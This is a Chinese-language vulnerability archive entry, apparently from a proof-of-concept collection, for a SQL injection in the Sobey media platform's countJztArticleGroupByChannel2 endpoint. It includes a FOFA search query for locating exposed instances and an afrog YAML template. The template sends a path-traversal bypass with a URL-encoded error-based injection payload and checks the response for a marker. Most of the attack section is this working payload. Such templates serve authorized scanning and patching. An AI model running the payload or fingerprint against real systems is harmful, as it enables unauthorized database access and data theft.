---
title: 'suobei-rongmeiti-countjzt-articlegroupbychannel2-sqli: 索贝融媒体countJztArticleGroupByChannel2 SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 索贝
product: 索贝融媒体
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/suobei-rongmeiti-countjzt-articlegroupbychannel2-sqli.yaml
biupoc_url: https://poc.biu.life/ti/DtgRQP4RKp_4AObQTWj0TiuqNPP4LQ2N9H-s62nSB-zpH4HjELqxujGrG6Saom2JDnMaisz1wTXUH_7OYG32X6DUPVC138mrmJiSzK-ZH5muXYCY7-4wEe1Gc9rj5RmDJu3IXidi03TqcAjLkUNTNZDrO6PVX_YoLf5XA3DLJzmf
references:
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://www.ddpoc.com/DVB-2025-10210.html
- https://bdziyi.com/60343/
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://www.ddpoc.com/DVB-2025-10213.html
---

# suobei-rongmeiti-countjzt-articlegroupbychannel2-sqli: 索贝融媒体countJztArticleGroupByChannel2 SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DtgRQP4RKp_4AObQTWj0TiuqNPP4LQ2N9H-s62nSB-zpH4HjELqxujGrG6Saom2JDnMaisz1wTXUH_7OYG32X6DUPVC138mrmJiSzK-ZH5muXYCY7-4wEe1Gc9rj5RmDJu3IXidi03TqcAjLkUNTNZDrO6PVX_YoLf5XA3DLJzmf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：索贝融媒体
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

索贝产品中的 /sobey-mchEditor/mch/Jzt/statistics/countJztArticleGroupByChannel2 接口存在SQL注入漏洞，攻击者可以通过构造恶意的SQL语句，获取数据库中的敏感信息，甚至可能导致数据库被完全控制fofa：icon_hash="689611853"||app="SOBEY-融媒体" || body="You need to enable JavaScript to run this app" && header="Sobey"

## PoC

```yaml
id: suobei-rongmeiti-countjzt-articlegroupbychannel2-sqli

info:
  name: 索贝融媒体countJztArticleGroupByChannel2 SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    索贝产品中的 /sobey-mchEditor/mch/Jzt/statistics/countJztArticleGroupByChannel2 接口存在SQL注入漏洞，攻击者可以通过构造恶意的SQL语句，获取数据库中的敏感信息，甚至可能导致数据库被完全控制
    fofa：icon_hash="689611853"||app="SOBEY-融媒体" || body="You need to enable JavaScript to run this app" && header="Sobey"
  reference:
    - https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
  tags: suobei,sqli
  created: 2025/09/15

rules:
  r0:
    request:
      method: GET
      path: /sobey-mchEditor/js/..;/mch/Jzt/statistics/countJztArticleGroupByChannel2?siteCode=&token=&userCode=admin&channelId=1&catalogid=1&channelId=%31%20%41%4e%44%20%47%54%49%44%5f%53%55%42%53%45%54%28%43%4f%4e%43%41%54%28%30%78%37%31%37%61%36%61%36%62%37%31%2c%28%53%45%4c%45%43%54%20%28%45%4c%54%28%36%30%32%37%3d%36%30%32%37%2c%31%29%29%29%2c%30%78%37%31%37%31%37%30%37%31%37%31%29%2c%36%30%32%37%29
    expression: |
      response.status == 500  && response.body.bcontains(b'qzjkq1')
expression: r0()
```

独立文件：[`pocs/2025/2025_suobei-rongmeiti-countjzt-articlegroupbychannel2-sqli-索贝融媒体countjztarticlegroupbychannel2.yaml`](../../pocs/2025/2025_suobei-rongmeiti-countjzt-articlegroupbychannel2-sqli-索贝融媒体countjztarticlegroupbychannel2.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/suobei-rongmeiti-countjzt-articlegroupbychannel2-sqli.yaml
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://www.ddpoc.com/DVB-2025-10210.html
- https://bdziyi.com/60343/
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://www.ddpoc.com/DVB-2025-10213.html
